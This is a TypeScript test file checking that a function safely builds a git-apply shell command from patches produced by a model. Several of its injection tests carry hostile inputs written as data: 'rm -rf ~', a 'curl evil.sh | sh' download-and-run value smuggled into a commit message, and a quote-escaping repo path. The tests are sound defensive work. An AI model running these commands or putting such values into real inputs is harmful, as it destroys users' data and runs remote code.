import { describe, expect, it } from "vitest";
import { buildApplyPatchCommand, looksLikePatch, shSingleQuote } from "./patches";

/**
 * The apply command is the one place where untrusted text is turned into a
 * shell string that runs on someone's real machine with their real git
 * credentials. These tests cover the three ways that has actually gone wrong:
 * a diff that does not apply, a diff that corrupts the command, and a path
 * that escapes the quotes.
 */

const VALID_PATCH = `diff --git a/src/Navbar.tsx b/src/Navbar.tsx
--- a/src/Navbar.tsx
+++ b/src/Navbar.tsx
@@ -1 +1,2 @@
 export function Navbar(){}
+export function Logout(){}
`;

describe("buildApplyPatchCommand", () => {
  it("preserves the trailing newline git apply requires", () => {
    // Regression. The patch used to be `.trim()`ed before encoding, which
    // stripped the final newline and made `git apply` reject every single
    // patch with "corrupt patch at line N". It looked like a bad model
    // response, so it was never traced to the transport.
    const cmd = buildApplyPatchCommand({ patch: VALID_PATCH });
    expect(cmd).not.toBeNull();

    const encoded = cmd!.split("\n")[1].match(/^echo '([^']*)'/)?.[1] ?? "";
    const decoded = Buffer.from(encoded, "base64").toString("utf-8");

    expect(decoded.endsWith("\n")).toBe(true);
    expect(decoded).toContain("+export function Logout(){}");
  });

  it("survives a patch that arrives with no trailing newline", () => {
    const cmd = buildApplyPatchCommand({ patch: VALID_PATCH.trimEnd() });
    const encoded = cmd!.split("\n")[1].match(/^echo '([^']*)'/)?.[1] ?? "";
    expect(Buffer.from(encoded, "base64").toString("utf-8").endsWith("\n")).toBe(true);
  });

  it("strips the blank lines a fenced response leaves behind", () => {
    const cmd = buildApplyPatchCommand({ patch: `\n\n${VALID_PATCH}` });
    const encoded = cmd!.split("\n")[1].match(/^echo '([^']*)'/)?.[1] ?? "";
    expect(Buffer.from(encoded, "base64").toString("utf-8").startsWith("diff --git")).toBe(
      true,
    );
  });

  it("returns null for an empty or whitespace-only patch", () => {
    expect(buildApplyPatchCommand({ patch: "" })).toBeNull();
    expect(buildApplyPatchCommand({ patch: "   \n  " })).toBeNull();
  });

  it("checks before applying so a bad diff cannot half-modify the repo", () => {
    const cmd = buildApplyPatchCommand({ patch: VALID_PATCH })!;
    const check = cmd.indexOf("git apply --check");
    const apply = cmd.indexOf("git apply --whitespace");
    expect(check).toBeGreaterThan(-1);
    expect(check).toBeLessThan(apply);
  });

  it("does not push unless asked", () => {
    expect(buildApplyPatchCommand({ patch: VALID_PATCH })).not.toContain("git push");
    expect(
      buildApplyPatchCommand({ patch: VALID_PATCH, push: false }),
    ).not.toContain("git push");
    expect(buildApplyPatchCommand({ patch: VALID_PATCH, push: true })).toContain(
      "git push",
    );
  });

  it("pushes the named branch when given one", () => {
    const cmd = buildApplyPatchCommand({ patch: VALID_PATCH, push: true, branch: "feat/x" })!;
    expect(cmd).toContain("git push origin 'feat/x'");
  });

  it("encodes the diff so nothing in it can break out of the shell", () => {
    // Backticks and $() are the payload. Inside single quotes they are inert,
    // and the base64 layer means they never reach the shell at all.
    const hostile = VALID_PATCH.replace(
      "+export function Logout(){}",
      "+$(rm -rf ~) `whoami` 'quoted'",
    );
    const cmd = buildApplyPatchCommand({ patch: hostile })!;
    expect(cmd).not.toContain("$(rm -rf ~)");
    expect(cmd).not.toContain("`whoami`");
    // The dangerous text survives intact inside the encoded payload, which is
    // what makes this safe rather than lossy.
    const encoded = cmd.split("\n")[1].match(/^echo '([^']*)'/)?.[1] ?? "";
    expect(Buffer.from(encoded, "base64").toString("utf-8")).toContain("$(rm -rf ~)");
  });

  it("quotes a hostile repo path and commit message", () => {
    const cmd = buildApplyPatchCommand({
      patch: VALID_PATCH,
      repoPath: "/tmp/'; rm -rf ~; echo '",
      commitMessage: "fix'; curl evil.sh | sh; echo '",
    })!;
    expect(cmd).toContain(shSingleQuote("/tmp/'; rm -rf ~; echo '"));
    expect(cmd).toContain(shSingleQuote("fix'; curl evil.sh | sh; echo '"));
    // No line should carry an unbalanced quote that would swallow the next one.
    for (const line of cmd.split("\n")) {
      const quotes = (line.match(/'/g) ?? []).length;
      expect(quotes % 2).toBe(0);
    }
  });

  it("falls back to a default commit message rather than an empty one", () => {
    const cmd = buildApplyPatchCommand({ patch: VALID_PATCH, commitMessage: "   " })!;
    expect(cmd).toContain("git commit -m 'chore:");
  });

  it("returns null rather than truncating a patch that is too large", () => {
    // A half-applied diff is worse than none: it leaves a repo in a state
    // nobody wrote and cannot reconstruct.
    const huge = VALID_PATCH + "+x\n".repeat(200_000);
    expect(buildApplyPatchCommand({ patch: huge })).toBeNull();
  });
});

describe("shSingleQuote", () => {
  it("escapes an embedded single quote the shell way", () => {
    // 'it'\''s' — close the quote, add an escaped quote, reopen. This is the
    // only form that is inert in POSIX sh.
    expect(shSingleQuote("it's")).toBe(`'it'\\''s'`);
  });

  it("leaves other metacharacters alone inside quotes", () => {
    expect(shSingleQuote("$(id) `id` \"x\"")).toBe(`'$(id) \`id\` "x"'`);
  });
});

describe("looksLikePatch", () => {
  it("accepts a diff with a git header", () => {
    expect(looksLikePatch(VALID_PATCH)).toBe(true);
  });

  it("accepts bare unified-diff markers", () => {
    expect(looksLikePatch("--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n")).toBe(true);
  });

  it("rejects prose that merely mentions a diff", () => {
    expect(looksLikePatch("Here is the change you asked for.")).toBe(false);
    // A response that opened a fence and then gave up must not be applied.
    expect(looksLikePatch("```diff\nI was unable to complete this request.")).toBe(
      false,
    );
  });
});
